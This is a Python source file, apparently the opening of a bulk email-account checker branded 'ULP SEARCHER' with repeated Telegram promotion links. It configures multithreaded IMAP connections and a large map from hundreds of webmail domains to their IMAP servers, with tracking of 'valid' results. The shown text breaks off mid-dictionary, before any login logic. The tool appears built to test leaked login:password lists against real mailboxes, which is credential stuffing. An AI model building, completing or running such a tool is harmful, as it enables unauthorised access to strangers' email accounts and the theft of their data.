from __future__ import annotations
import os
import sys
import csv
import ssl
import socket
import imaplib
import time
import threading
from collections import deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path
from typing import Any, Optional

try:
    from rich.align import Align
    from rich.box import (
        ROUNDED, DOUBLE, HEAVY, HEAVY_EDGE, SIMPLE_HEAD, SIMPLE,
        MINIMAL, MINIMAL_HEAVY_HEAD, HORIZONTALS, SQUARE,
    )
    from rich.columns import Columns
    from rich.console import Console, Group, RenderableType
    from rich.live import Live
    from rich.layout import Layout
    from rich.markup import escape
    from rich.panel import Panel
    from rich.rule import Rule
    from rich.spinner import Spinner
    from rich.table import Table
    from rich.text import Text
    from rich.theme import Theme
    from rich.tree import Tree
except ImportError:
    print("  missing dependency → pip install rich")
    sys.exit(1)

THEME = Theme({
    "primary":  "bold bright_cyan",
    "accent":   "bold bright_magenta",
    "success":  "bold bright_green",
    "danger":   "bold bright_red",
    "warning":  "bold bright_yellow",
    "info":     "bright_white",
    "dim":      "dim white",
    "muted":    "dim bright_black",
    "border":   "bright_cyan",
    "title":    "bold bright_white",
    "banner":   "bold bright_cyan",
    "credit":   "bold bright_magenta",
})
console = Console(theme=THEME, highlight=False, soft_wrap=False)

VERSION       = "3.0"
WORKERS       = 25
TIMEOUT       = 20
RECENT_LOG    = 40
RECENT_VALID  = 200
OUTPUT_DIR    = Path(".")
MAX_FALLBACK  = 2
MAX_LINES_PER_FILE = 1000
SEARCH_KEYWORD = ""

HEADER_LINES = (
    "ULP SEARCHER - https://t.me/UltimateUlpSearchBot\n"
    "TELEGRAM CHANNELS - https://t.me/+G921URFoR4oyNWI0\n"
) * 10

COUNTRY_NAMES = {
    "US": "UNITED STATES", "GB": "UNITED KINGDOM", "CA": "CANADA", "AU": "AUSTRALIA",
    "DE": "GERMANY", "FR": "FRANCE", "IT": "ITALY", "ES": "SPAIN", "BR": "BRAZIL",
    "IN": "INDIA", "JP": "JAPAN", "KR": "SOUTH KOREA", "CN": "CHINA", "RU": "RUSSIA",
    "MX": "MEXICO", "SA": "SAUDI ARABIA", "AE": "UAE", "TR": "TURKEY", "NL": "NETHERLANDS",
    "SE": "SWEDEN", "NO": "NORWAY", "DK": "DENMARK", "FI": "FINLAND", "PL": "POLAND",
    "CZ": "CZECHIA", "GR": "GREECE", "PT": "PORTUGAL", "IE": "IRELAND", "CH": "SWITZERLAND",
    "AT": "AUSTRIA", "BE": "BELGIUM", "IS": "ICELAND", "NZ": "NEW ZEALAND", "SG": "SINGAPORE",
    "MY": "MALAYSIA", "ID": "INDONESIA", "TH": "THAILAND", "VN": "VIETNAM", "PH": "PHILIPPINES",
    "PK": "PAKISTAN", "AR": "ARGENTINA", "CL": "CHILE", "CO": "COLOMBIA", "IL": "ISRAEL",
    "IR": "IRAN", "EG": "EGYPT", "NG": "NIGERIA", "KE": "KENYA", "MA": "MOROCCO",
    "UNKNOWN": "UNKNOWN"
}

FLAGS = {
    "US": "🇺🇸", "GB": "🇬🇧", "CA": "🇨🇦", "AU": "🇦🇺", "DE": "🇩🇪",
    "FR": "🇫🇷", "IT": "🇮🇹", "ES": "🇪🇸", "BR": "🇧🇷", "IN": "🇮🇳",
    "JP": "🇯🇵", "KR": "🇰🇷", "CN": "🇨🇳", "RU": "🇷🇺", "MX": "🇲🇽",
    "SA": "🇸🇦", "AE": "🇦🇪", "TR": "🇹🇷", "NL": "🇳🇱", "SE": "🇸🇪",
    "NO": "🇳🇴", "DK": "🇩🇰", "FI": "🇫🇮", "PL": "🇵🇱", "CZ": "🇨🇿",
    "GR": "🇬🇷", "PT": "🇵🇹", "IE": "🇮🇪", "CH": "🇨🇭", "AT": "🇦🇹",
    "BE": "🇧🇪", "IS": "🇮🇸", "NZ": "🇳🇿", "SG": "🇸🇬", "MY": "🇲🇾",
    "ID": "🇮🇩", "TH": "🇹🇭", "VN": "🇻🇳", "PH": "🇵🇭", "PK": "🇵🇰",
    "AR": "🇦🇷", "CL": "🇨🇱", "CO": "🇨🇴", "IL": "🇮🇱", "IR": "🇮🇷",
    "EG": "🇪🇬", "NG": "🇳🇬", "KE": "🇰🇪", "MA": "🇲🇦", "UNKNOWN": "🏴"
}

PROVIDER_COUNTRY = {
    "gmail.com": "US", "googlemail.com": "US", "yahoo.com": "US", "ymail.com": "US",
    "outlook.com": "US", "hotmail.com": "US", "live.com": "US", "msn.com": "US",
    "aol.com": "US", "icloud.com": "US", "me.com": "US", "mac.com": "US",
    "gmx.com": "US", "gmx.net": "DE", "gmx.de": "DE", "web.de": "DE", "t-online.de": "DE",
    "freenet.de": "DE", "1und1.de": "DE", "mail.com": "US", "zoho.com": "US",
    "yandex.com": "RU", "yandex.ru": "RU", "blueyonder.co.uk": "GB", "ntlworld.com": "GB",
    "virginmedia.com": "GB", "btinternet.com": "GB", "sky.com": "GB", "talktalk.net": "GB",
    "orange.fr": "FR", "free.fr": "FR", "laposte.net": "FR", "libero.it": "IT",
    "seznam.cz": "CZ", "wp.pl": "PL", "o2.pl": "PL", "interia.pl": "PL",
    "rambler.ru": "RU", "mail.ru": "RU", "naver.com": "KR", "qq.com": "CN",
    "comcast.net": "US", "verizon.net": "US", "att.net": "US", "cox.net": "US",
    "sbcglobal.net": "US", "bellsouth.net": "US", "charter.net": "US", "shaw.ca": "CA",
    "rogers.com": "CA", "telus.net": "CA", "bigpond.com": "AU", "optusnet.com.au": "AU",
    "xtra.co.nz": "NZ", "posteo.de": "DE", "mailbox.org": "DE", "windstream.net": "US",
}

TLD_COUNTRY = {
    "uk": "GB", "de": "DE", "fr": "FR", "it": "IT", "es": "ES", "nl": "NL",
    "be": "BE", "ch": "CH", "at": "AT", "se": "SE", "no": "NO", "dk": "DK",
    "fi": "FI", "ie": "IE", "pt": "PT", "pl": "PL", "cz": "CZ", "sk": "SK",
    "hu": "HU", "ro": "RO", "bg": "BG", "gr": "GR", "tr": "TR", "ru": "RU",
    "ua": "UA", "us": "US", "ca": "CA", "au": "AU", "nz": "NZ", "za": "ZA",
    "in": "IN", "pk": "PK", "bd": "BD", "jp": "JP", "kr": "KR", "cn": "CN",
    "tw": "TW", "hk": "HK", "sg": "SG", "my": "MY", "th": "TH", "vn": "VN",
    "ph": "PH", "id": "ID", "br": "BR", "mx": "MX", "ar": "AR", "cl": "CL",
    "co": "CO", "il": "IL", "ir": "IR", "sa": "SA", "ae": "AE", "eg": "EG",
    "ng": "NG", "ke": "KE", "ma": "MA",
}

def country_for(email: str) -> str:
    if "@" not in email: return "UNKNOWN"
    domain = email.split("@", 1)[1].lower()
    if domain in PROVIDER_COUNTRY: return PROVIDER_COUNTRY[domain]
    tld = domain.rsplit(".", 1)[-1]
    return TLD_COUNTRY.get(tld, tld.upper() if len(tld) == 2 else "UNKNOWN")

def _grp(host: str, *domains: str, port: int = 993, mode: str = "ssl") -> dict:
    return {d: (host, port, mode) for d in domains}

PROVIDERS: dict[str, tuple[str, int, str]] = {}
PROVIDERS.update(_grp("imap.gmail.com", "gmail.com", "googlemail.com"))
_MS = "outlook.office365.com"
PROVIDERS.update(_grp(_MS,
    "outlook.com", "outlook.co.uk", "outlook.de", "outlook.fr", "outlook.it",
    "outlook.es", "outlook.nl", "outlook.be", "outlook.at", "outlook.ch",
    "outlook.dk", "outlook.se", "outlook.no", "outlook.fi", "outlook.ie",
    "outlook.pt", "outlook.gr", "outlook.pl", "outlook.cz", "outlook.ro",
    "outlook.hu", "outlook.bg", "outlook.co.jp", "outlook.jp", "outlook.kr",
    "outlook.com.au", "outlook.co.nz", "outlook.co.in", "outlook.com.sg",
    "outlook.com.my", "outlook.co.id", "outlook.ph", "outlook.com.vn",
    "outlook.com.hk", "outlook.com.tw", "outlook.com.br", "outlook.com.mx",
    "outlook.com.ar", "outlook.com.tr", "outlook.com.sa", "outlook.ae",
))
PROVIDERS.update(_grp(_MS,
    "hotmail.com", "hotmail.co.uk", "hotmail.de", "hotmail.fr", "hotmail.it",
    "hotmail.es", "hotmail.nl", "hotmail.be", "hotmail.at", "hotmail.ch",
    "hotmail.dk", "hotmail.se", "hotmail.no", "hotmail.fi", "hotmail.ie",
    "hotmail.pt", "hotmail.gr", "hotmail.pl", "hotmail.cz", "hotmail.ro",
    "hotmail.co.jp", "hotmail.com.au", "hotmail.co.nz", "hotmail.co.in",
    "hotmail.com.br", "hotmail.com.mx", "hotmail.com.ar", "hotmail.com.tr",
    "hotmail.com.sa", "hotmail.ae",
))
PROVIDERS.update(_grp(_MS,
    "live.com", "live.co.uk", "live.de", "live.fr", "live.it", "live.es",
    "live.nl", "live.be", "live.at", "live.ch", "live.dk", "live.se",
    "live.no", "live.fi", "live.ie", "live.pt", "live.pl", "live.cz",
    "live.ro", "live.co.jp", "live.jp", "live.kr", "live.com.au",
    "live.co.nz", "live.co.in", "live.com.sg", "live.com.my", "live.co.id",
    "live.ph", "live.com.vn", "live.com.hk", "live.com.tw", "live.com.br",
    "live.com.mx", "live.com.ar", "live.com.tr", "live.com.sa",
    "msn.com",
))
_YH = "imap.mail.yahoo.com"
PROVIDERS.update(_grp(_YH,
    "yahoo.com", "yahoo.co.uk", "yahoo.de", "yahoo.fr", "yahoo.it",
    "yahoo.es", "yahoo.nl", "yahoo.be", "yahoo.at", "yahoo.ch",
    "yahoo.dk", "yahoo.se", "yahoo.no", "yahoo.fi", "yahoo.ie",
    "yahoo.pt", "yahoo.gr", "yahoo.ro", "yahoo.pl", "yahoo.cz",
    "yahoo.hu", "yahoo.bg", "yahoo.co.jp", "yahoo.co.kr",
    "yahoo.com.au", "yahoo.co.nz", "yahoo.co.in", "yahoo.com.sg",
    "yahoo.com.my", "yahoo.co.id", "yahoo.com.ph", "yahoo.com.vn",
    "yahoo.com.hk", "yahoo.com.tw", "yahoo.com.br", "yahoo.com.mx",
    "yahoo.com.ar", "yahoo.com.co", "yahoo.com.pe", "yahoo.com.tr",
    "yahoo.com.sa", "yahoo.ae", "yahoo.com.ng", "yahoo.co.za",
    "yahoo.co.il", "ymail.com", "rocketmail.com",
))
PROVIDERS.update(_grp("imap.aol.com", "aol.com", "aol.co.uk", "aol.de", "aol.fr", "aol.it", "aol.es", "aol.jp", "aol.ca", "aim.com"))
PROVIDERS.update(_grp("imap.mail.me.com", "icloud.com", "me.com", "mac.com"))
PROVIDERS.update(_grp("imap.yandex.com", "yandex.com", "yandex.ru", "yandex.by", "yandex.kz", "yandex.ua", "ya.ru", "yandex.com.tr"))
PROVIDERS.update(_grp("imap.mail.ru", "mail.ru", "inbox.ru", "bk.ru", "list.ru", "internet.ru"))
PROVIDERS.update(_grp("imap.zoho.com", "zoho.com", "zohomail.com"))
PROVIDERS.update(_grp("imap.zoho.in", "zoho.in"))
PROVIDERS.update(_grp("imap.zoho.eu", "zoho.eu"))
PROVIDERS.update(_grp("imap.zoho.com.au", "zoho.com.au"))
PROVIDERS.update(_grp("imap.zoho.jp", "zoho.jp"))
PROVIDERS.update(_grp("imap.gmx.com", "gmx.com", "gmx.co.uk", "gmx.fr", "gmx.es", "gmx.us"))
PROVIDERS.update(_grp("imap.gmx.net", "gmx.net", "gmx.de", "gmx.at", "gmx.ch"))
PROVIDERS.update({
    "web.de": ("imap.web.de", 993, "ssl"), "freenet.de": ("imap.freenet.de", 993, "ssl"),
    "t-online.de": ("secureimap.t-online.de", 993, "ssl"), "1und1.de": ("imap.1und1.de", 993, "ssl"),
    "online.de": ("imap.1und1.de", 993, "ssl"), "arcor.de": ("imap.arcor.de", 993, "ssl"),
})
PROVIDERS.update({
    "posteo.de": ("posteo.de", 993, "ssl"), "posteo.net": ("posteo.de", 993, "ssl"),
    "mailbox.org": ("imap.mailbox.org", 993, "ssl"), "hushmail.com": ("imap.hushmail.com", 993, "ssl"),
    "hush.com": ("imap.hushmail.com", 993, "ssl"), "hushmail.me": ("imap.hushmail.com", 993, "ssl"),
    "runbox.com": ("imap.runbox.com", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.fastmail.com", "fastmail.com", "fastmail.fm", "fastmail.us", "fastmail.co.uk"))
PROVIDERS.update({
    "tutanota.com": ("imap.tutanota.com", 993, "ssl"), "tuta.io": ("imap.tutanota.com", 993, "ssl"),
    "tuta.com": ("imap.tutanota.com", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.mail.com",
    "mail.com", "email.com", "usa.com", "post.com", "europe.com", "dr.com",
    "consultant.com", "engineer.com", "doctor.com", "lawyer.com", "musician.org",
    "programmer.net", "teacher.com", "accountant.com", "scientist.com",
    "executive.com", "techie.com", "linuxmail.org", "iname.com", "mymail.com",
))
PROVIDERS.update(_grp("mail.btinternet.com", "btinternet.com", "btopenworld.com"))
PROVIDERS.update({
    "virginmedia.com": ("imap.virginmedia.com", 993, "ssl"),
    "ntlworld.com": ("imap.ntlworld.com", 993, "ssl"),
    "sky.com": ("imap.tools.sky.com", 993, "ssl"),
    "talktalk.net": ("imap.talktalk.net", 993, "ssl"),
    "plus.net": ("imap.plus.net", 993, "ssl"),
    "waitrose.com": ("imap.waitrose.com", 993, "ssl"),
    "tesco.net": ("imap.tesco.net", 993, "ssl"),
    "freeserve.co.uk": ("imap.freeserve.co.uk", 993, "ssl"),
    "supanet.com": ("imap.supanet.com", 993, "ssl"),
    "ukonline.co.uk": ("imap.ukonline.co.uk", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.tiscali.co.uk", "tiscali.co.uk", "lineone.net"))
PROVIDERS.update(_grp("imap.orange.net", "orange.net", "orangehome.co.uk"))
PROVIDERS.update({
    "comcast.net": ("imap.comcast.net", 993, "ssl"),
    "verizon.net": ("imap.verizon.net", 993, "ssl"),
    "cox.net": ("imap.cox.net", 993, "ssl"),
    "charter.net": ("mobile.charter.net", 993, "ssl"),
    "earthlink.net": ("imap.earthlink.net", 993, "ssl"),
    "windstream.net": ("imap.windstream.net", 993, "ssl"),
    "centurylink.net": ("imap.centurylink.net", 993, "ssl"),
    "q.com": ("imap.q.com", 993, "ssl"),
    "suddenlink.net": ("imap.suddenlink.net", 993, "ssl"),
    "wowway.com": ("imap.wowway.com", 993, "ssl"),
    "mediacomcc.com": ("imap.mediacomcc.com", 993, "ssl"),
    "optimum.net": ("imap.optimum.net", 993, "ssl"),
    "rcn.com": ("imap.rcn.com", 993, "ssl"),
    "juno.com": ("imap.juno.com", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.mail.att.net",
    "att.net", "sbcglobal.net", "pacbell.net", "bellsouth.net", "ameritech.net",
    "prodigy.net", "flash.net", "nvbell.net", "swbell.net", "wans.net",
))
PROVIDERS.update(_grp("imap.rr.com",
    "roadrunner.com", "rr.com", "twc.com", "brighthouse.com", "hawaii.rr.com",
))
PROVIDERS.update(_grp("imap.frontier.com", "frontier.com", "frontiernet.net"))
PROVIDERS.update(_grp("imap.netzero.com", "netzero.net", "netzero.com", "bluelight.com"))
PROVIDERS.update(_grp("imap.wanadoo.fr", "wanadoo.fr"))
PROVIDERS.update(_grp("imap.orange.fr", "orange.fr"))
PROVIDERS.update({
    "free.fr": ("imap.free.fr", 993, "ssl"), "sfr.fr": ("imap.sfr.fr", 993, "ssl"),
    "neuf.fr": ("imap.neuf.fr", 993, "ssl"), "numericable.fr": ("imap.numericable.fr", 993, "ssl"),
    "bbox.fr": ("imap.bbox.fr", 993, "ssl"), "laposte.net": ("imap.laposte.net", 993, "ssl"),
    "club-internet.fr": ("imap.club-internet.fr", 993, "ssl"),
    "aliceadsl.fr": ("imap.aliceadsl.fr", 993, "ssl"),
    "9online.fr": ("imap.9online.fr", 993, "ssl"), "cegetel.net": ("imap.cegetel.net", 993, "ssl"),
})
PROVIDERS.update({
    "tiscali.it": ("imap.tiscali.it", 993, "ssl"), "libero.it": ("imap.libero.it", 993, "ssl"),
    "virgilio.it": ("imap.virgilio.it", 993, "ssl"), "tin.it": ("imap.tin.it", 993, "ssl"),
    "alice.it": ("imap.alice.it", 993, "ssl"), "fastwebnet.it": ("imap.fastwebnet.it", 993, "ssl"),
    "telecomitalia.it": ("imap.telecomitalia.it", 993, "ssl"),
    "inwind.it": ("imap.inwind.it", 993, "ssl"),
})
PROVIDERS.update({
    "wanadoo.es": ("imap.wanadoo.es", 993, "ssl"), "telefonica.net": ("imap.telefonica.net", 993, "ssl"),
    "terra.es": ("imap.terra.es", 993, "ssl"), "ya.com": ("imap.ya.com", 993, "ssl"),
    "ono.com": ("imap.ono.com", 993, "ssl"), "movistar.es": ("imap.movistar.es", 993, "ssl"),
    "euskaltel.net": ("imap.euskaltel.net", 993, "ssl"),
})
PROVIDERS.update({
    "xs4all.nl": ("imap.xs4all.nl", 993, "ssl"), "ziggo.nl": ("imap.ziggo.nl", 993, "ssl"),
    "kpnmail.nl": ("imap.kpnmail.nl", 993, "ssl"), "hetnet.nl": ("imap.hetnet.nl", 993, "ssl"),
    "planet.nl": ("imap.planet.nl", 993, "ssl"), "online.nl": ("imap.online.nl", 993, "ssl"),
    "home.nl": ("imap.home.nl", 993, "ssl"), "upcmail.nl": ("imap.upcmail.nl", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.telia.com", "telia.com"))
PROVIDERS.update(_grp("imap.telia.se", "telia.se"))
PROVIDERS.update(_grp("imap.telia.dk", "telia.dk"))
PROVIDERS.update({
    "telenor.no": ("imap.telenor.no", 993, "ssl"), "telenor.se": ("imap.telenor.se", 993, "ssl"),
    "online.no": ("imap.online.no", 993, "ssl"), "c2i.net": ("imap.c2i.net", 993, "ssl"),
    "bredband.net": ("imap.bredband.net", 993, "ssl"), "comhem.se": ("imap.comhem.se", 993, "ssl"),
    "bahnhof.se": ("imap.bahnhof.se", 993, "ssl"), "spray.se": ("imap.spray.se", 993, "ssl"),
    "passagen.se": ("imap.passagen.se", 993, "ssl"), "tele2.se": ("imap.tele2.se", 993, "ssl"),
    "tele2.no": ("imap.tele2.no", 993, "ssl"), "tele2.com": ("imap.tele2.com", 993, "ssl"),
    "elisa.fi": ("imap.elisa.fi", 993, "ssl"), "saunalahti.fi": ("imap.saunalahti.fi", 993, "ssl"),
    "luukku.com": ("imap.luukku.com", 993, "ssl"), "suomi24.fi": ("imap.suomi24.fi", 993, "ssl"),
    "kolumbus.fi": ("imap.kolumbus.fi", 993, "ssl"),
})
PROVIDERS.update({
    "seznam.cz": ("imap.seznam.cz", 993, "ssl"), "centrum.cz": ("imap.centrum.cz", 993, "ssl"),
    "email.cz": ("imap.email.cz", 993, "ssl"), "volny.cz": ("imap.volny.cz", 993, "ssl"),
    "atlas.cz": ("imap.atlas.cz", 993, "ssl"), "azet.sk": ("imap.azet.sk", 993, "ssl"),
    "zoznam.sk": ("imap.zoznam.sk", 993, "ssl"), "post.sk": ("imap.post.sk", 993, "ssl"),
    "wp.pl": ("imap.wp.pl", 993, "ssl"), "onet.pl": ("imap.onet.pl", 993, "ssl"),
    "o2.pl": ("imap.o2.pl", 993, "ssl"), "interia.pl": ("imap.interia.pl", 993, "ssl"),
    "gazeta.pl": ("imap.gazeta.pl", 993, "ssl"), "tlen.pl": ("imap.tlen.pl", 993, "ssl"),
    "poczta.onet.pl": ("imap.poczta.onet.pl", 993, "ssl"), "rambler.ru": ("imap.rambler.ru", 993, "ssl"),
    "ukr.net": ("imap.ukr.net", 993, "ssl"), "i.ua": ("imap.i.ua", 993, "ssl"),
    "meta.ua": ("imap.meta.ua", 993, "ssl"), "mail.bg": ("imap.mail.bg", 993, "ssl"),
    "abv.bg": ("imap.abv.bg", 993, "ssl"),
})
PROVIDERS.update({
    "naver.com": ("imap.naver.com", 993, "ssl"), "hanmail.net": ("imap.hanmail.net", 993, "ssl"),
    "daum.net": ("imap.daum.net", 993, "ssl"), "nate.com": ("imap.nate.com", 993, "ssl"),
    "korea.com": ("imap.korea.com", 993, "ssl"), "chollian.net": ("imap.chollian.net", 993, "ssl"),
    "dreamwiz.com": ("imap.dreamwiz.com", 993, "ssl"), "kornet.net": ("imap.kornet.net", 993, "ssl"),
    "paran.com": ("imap.paran.com", 993, "ssl"),
})
PROVIDERS.update({
    "nifty.com": ("imap.nifty.com", 993, "ssl"), "biglobe.ne.jp": ("imap.biglobe.ne.jp", 993, "ssl"),
    "so-net.ne.jp": ("imap.so-net.ne.jp", 993, "ssl"), "ocn.ne.jp": ("imap.ocn.ne.jp", 993, "ssl"),
    "plala.or.jp": ("imap.plala.or.jp", 993, "ssl"), "infoseek.jp": ("imap.infoseek.jp", 993, "ssl"),
    "goo.jp": ("imap.goo.jp", 993, "ssl"), "excite.co.jp": ("imap.excite.co.jp", 993, "ssl"),
    "ybb.ne.jp": ("imap.ybb.ne.jp", 993, "ssl"), "mopera.net": ("imap.mopera.net", 993, "ssl"),
    "docomo.ne.jp": ("imap.spmode.ne.jp", 993, "ssl"), "ezweb.ne.jp": ("imap.au.com", 993, "ssl"),
    "softbank.ne.jp": ("imap.softbank.ne.jp", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.qq.com", "qq.com", "foxmail.com"))
PROVIDERS.update({
    "163.com": ("imap.163.com", 993, "ssl"), "126.com": ("imap.126.com", 993, "ssl"),
    "yeah.net": ("imap.yeah.net", 993, "ssl"), "188.com": ("imap.188.com", 993, "ssl"),
    "21cn.com": ("imap.21cn.com", 993, "ssl"), "sina.com": ("imap.sina.com", 993, "ssl"),
    "sina.cn": ("imap.sina.cn", 993, "ssl"), "sohu.com": ("imap.sohu.com", 993, "ssl"),
    "139.com": ("imap.139.com", 993, "ssl"), "wo.cn": ("imap.wo.cn", 993, "ssl"),
    "189.cn": ("imap.189.cn", 993, "ssl"), "aliyun.com": ("imap.aliyun.com", 993, "ssl"),
    "tom.com": ("imap.tom.com", 993, "ssl"), "263.net": ("imap.263.net", 993, "ssl"),
    "china.com": ("imap.china.com", 993, "ssl"), "netease.com": ("imap.163.com", 993, "ssl"),
    "vip.163.com": ("imap.vip.163.com", 993, "ssl"), "vip.126.com": ("imap.vip.126.com", 993, "ssl"),
    "vip.sina.com": ("imap.vip.sina.com", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.rediffmail.com", "rediffmail.com", "rediff.com"))
PROVIDERS.update({
    "sify.com": ("imap.sify.com", 993, "ssl"), "indiatimes.com": ("imap.indiatimes.com", 993, "ssl"),
    "in.com": ("imap.in.com", 993, "ssl"), "airtelmail.in": ("imap.airtelmail.in", 993, "ssl"),
    "mtnl.net.in": ("imap.mtnl.net.in", 993, "ssl"), "vsnl.net": ("imap.vsnl.net", 993, "ssl"),
    "vsnl.com": ("imap.vsnl.com", 993, "ssl"), "bsnl.in": ("imap.bsnl.in", 993, "ssl"),
    "dataone.in": ("imap.dataone.in", 993, "ssl"), "tataindicom.com": ("imap.tataindicom.com", 993, "ssl"),
})
PROVIDERS.update({
    "uol.com.br": ("imap.uol.com.br", 993, "ssl"), "bol.com.br": ("imap.bol.com.br", 993, "ssl"),
    "terra.com.br": ("imap.terra.com.br", 993, "ssl"), "ig.com.br": ("imap.ig.com.br", 993, "ssl"),
    "r7.com": ("imap.r7.com", 993, "ssl"), "zipmail.com.br": ("imap.zipmail.com.br", 993, "ssl"),
    "terra.com.mx": ("imap.terra.com.mx", 993, "ssl"), "fibertel.com.ar": ("imap.fibertel.com.ar", 993, "ssl"),
    "speedy.com.ar": ("imap.speedy.com.ar", 993, "ssl"), "ciudad.com.ar": ("imap.ciudad.com.ar", 993, "ssl"),
    "arnet.com.ar": ("imap.arnet.com.ar", 993, "ssl"), "prodigy.net.mx": ("imap.prodigy.net.mx", 993, "ssl"),
    "telcel.com": ("imap.telcel.com", 993, "ssl"), "vtr.net": ("imap.vtr.net", 993, "ssl"),
    "entelmail.cl": ("imap.entelmail.cl", 993, "ssl"), "etb.net.co": ("imap.etb.net.co", 993, "ssl"),
    "cantv.net": ("imap.cantv.net", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.globo.com", "globo.com", "globo.com.br"))
PROVIDERS.update({
    "maktoob.com": ("imap.maktoob.com", 993, "ssl"), "batelco.com.bh": ("imap.batelco.com.bh", 993, "ssl"),
    "sahilonline.net": ("imap.sahilonline.net", 993, "ssl"), "sananet.net": ("imap.sananet.net", 993, "ssl"),
    "cytanet.com.cy": ("imap.cytanet.com.cy", 993, "ssl"), "walla.co.il": ("imap.walla.co.il", 993, "ssl"),
    "walla.com": ("imap.walla.com", 993, "ssl"), "bezeqint.net": ("imap.bezeqint.net", 993, "ssl"),
    "netvision.net.il": ("imap.netvision.net.il", 993, "ssl"), "012.net.il": ("imap.012.net.il", 993, "ssl"),
})
PROVIDERS.update({
    "bigpond.com": ("imap.bigpond.com", 993, "ssl"), "optusnet.com.au": ("imap.optusnet.com.au", 993, "ssl"),
    "iinet.net.au": ("imap.iinet.net.au", 993, "ssl"), "westnet.com.au": ("imap.westnet.com.au", 993, "ssl"),
    "tpg.com.au": ("imap.tpg.com.au", 993, "ssl"), "internode.on.net": ("imap.internode.on.net", 993, "ssl"),
    "dodo.com.au": ("imap.dodo.com.au", 993, "ssl"), "iprimus.com.au": ("imap.iprimus.com.au", 993, "ssl"),
    "ozemail.com.au": ("imap.ozemail.com.au", 993, "ssl"), "xtra.co.nz": ("imap.xtra.co.nz", 993, "ssl"),
    "vodafone.co.nz": ("imap.vodafone.co.nz", 993, "ssl"), "slingshot.co.nz": ("imap.slingshot.co.nz", 993, "ssl"),
    "orcon.net.nz": ("imap.orcon.net.nz", 993, "ssl"),
})
PROVIDERS.update({
    "sympatico.ca": ("imap.sympatico.ca", 993, "ssl"), "bell.net": ("imap.bell.net", 993, "ssl"),
    "bell.ca": ("imap.bell.ca", 993, "ssl"), "shaw.ca": ("imap.shaw.ca", 993, "ssl"),
    "rogers.com": ("imap.rogers.com", 993, "ssl"), "videotron.ca": ("imap.videotron.ca", 993, "ssl"),
    "cogeco.ca": ("imap.cogeco.ca", 993, "ssl"), "telus.net": ("imap.telus.net", 993, "ssl"),
    "eastlink.ca": ("imap.eastlink.ca", 993, "ssl"), "accesscomm.ca": ("imap.accesscomm.ca", 993, "ssl"),
    "mts.net": ("imap.mts.net", 993, "ssl"), "sasktel.net": ("imap.sasktel.net", 993, "ssl"),
})
PROVIDERS.update({
    "telkomsa.net": ("imap.telkomsa.net", 993, "ssl"), "mweb.co.za": ("imap.mweb.co.za", 993, "ssl"),
    "webmail.co.za": ("imap.webmail.co.za", 993, "ssl"), "vodamail.co.za": ("imap.vodamail.co.za", 993, "ssl"),
    "mtnloaded.co.za": ("imap.mtnloaded.co.za", 993, "ssl"),
})
PROVIDERS.update({
    "lycos.com": ("imap.lycos.com", 993, "ssl"), "lycos.co.uk": ("imap.lycos.co.uk", 993, "ssl"),
    "lycos.de": ("imap.lycos.de", 993, "ssl"), "lycos.fr": ("imap.lycos.fr", 993, "ssl"),
    "lycos.it": ("imap.lycos.it", 993, "ssl"), "lycos.es": ("imap.lycos.es", 993, "ssl"),
    "lycosmail.com": ("imap.lycos.com", 993, "ssl"), "excite.com": ("imap.excite.com", 993, "ssl"),
    "excite.co.uk": ("imap.excite.co.uk", 993, "ssl"), "excite.it": ("imap.excite.it", 993, "ssl"),
    "excite.de": ("imap.excite.de", 993, "ssl"), "excite.fr": ("imap.excite.fr", 993, "ssl"),
})
PROVIDERS.update({
    "inbox.com": ("imap.inbox.com", 993, "ssl"), "mailinator.com": ("imap.mailinator.com", 993, "ssl"),
    "yopmail.com": ("imap.yopmail.com", 993, "ssl"), "privaterelay.appleid.com": ("imap.mail.me.com", 993, "ssl"),
    "tweakmail.com": ("imap.tweakmail.com", 993, "ssl"), "duck.com": ("imap.mail.me.com", 993, "ssl"),
    "duckduckgo.com": ("imap.mail.me.com", 993, "ssl"),
})
_BULK_MISC = {
    "webmail.co.uk": "imap.webmail.co.uk", "mailbox.co.uk": "imap.mailbox.co.uk",
    "email.co.uk": "imap.email.co.uk", "inbox.co.uk": "imap.inbox.co.uk",
    "mail.de": "imap.mail.de", "mail.at": "imap.mail.at", "mail.ch": "imap.mail.ch",
    "mail.li": "imap.mail.li", "mail.lu": "imap.mail.lu", "mail.mc": "imap.mail.mc",
    "email.de": "imap.email.de", "email.fr": "imap.email.fr", "email.it": "imap.email.it",
    "email.es": "imap.email.es", "email.pt": "imap.email.pt", "email.gr": "imap.email.gr",
    "email.nl": "imap.email.nl", "email.be": "imap.email.be", "email.at": "imap.email.at",
    "email.ch": "imap.email.ch", "email.dk": "imap.email.dk", "email.se": "imap.email.se",
    "email.no": "imap.email.no", "email.fi": "imap.email.fi", "email.ie": "imap.email.ie",
    "email.pl": "imap.email.pl", "email.cz": "imap.email.cz", "email.sk": "imap.email.sk",
    "email.hu": "imap.email.hu", "email.ro": "imap.email.ro", "email.bg": "imap.email.bg",
    "email.hr": "imap.email.hr", "email.si": "imap.email.si", "email.rs": "imap.email.rs",
    "email.ba": "imap.email.ba", "email.mk": "imap.email.mk", "email.al": "imap.email.al",
    "email.me": "imap.email.me", "email.ee": "imap.email.ee", "email.lv": "imap.email.lv",
    "email.lt": "imap.email.lt", "email.ua": "imap.email.ua", "email.by": "imap.email.by",
    "email.ru": "imap.email.ru", "email.kz": "imap.email.kz", "email.uz": "imap.email.uz",
    "email.kg": "imap.email.kg", "email.tj": "imap.email.tj", "email.tm": "imap.email.tm",
    "email.az": "imap.email.az", "email.am": "imap.email.am", "email.ge": "imap.email.ge",
    "email.md": "imap.email.md", "email.tr": "imap.email.tr", "email.sg": "imap.email.sg",
    "email.my": "imap.email.my", "email.id": "imap.email.id", "email.ph": "imap.email.ph",
    "email.th": "imap.email.th", "email.vn": "imap.email.vn", "email.kh": "imap.email.kh",
    "email.la": "imap.email.la", "email.mm": "imap.email.mm", "email.bn": "imap.email.bn",
    "email.hk": "imap.email.hk", "email.tw": "imap.email.tw", "email.kr": "imap.email.kr",
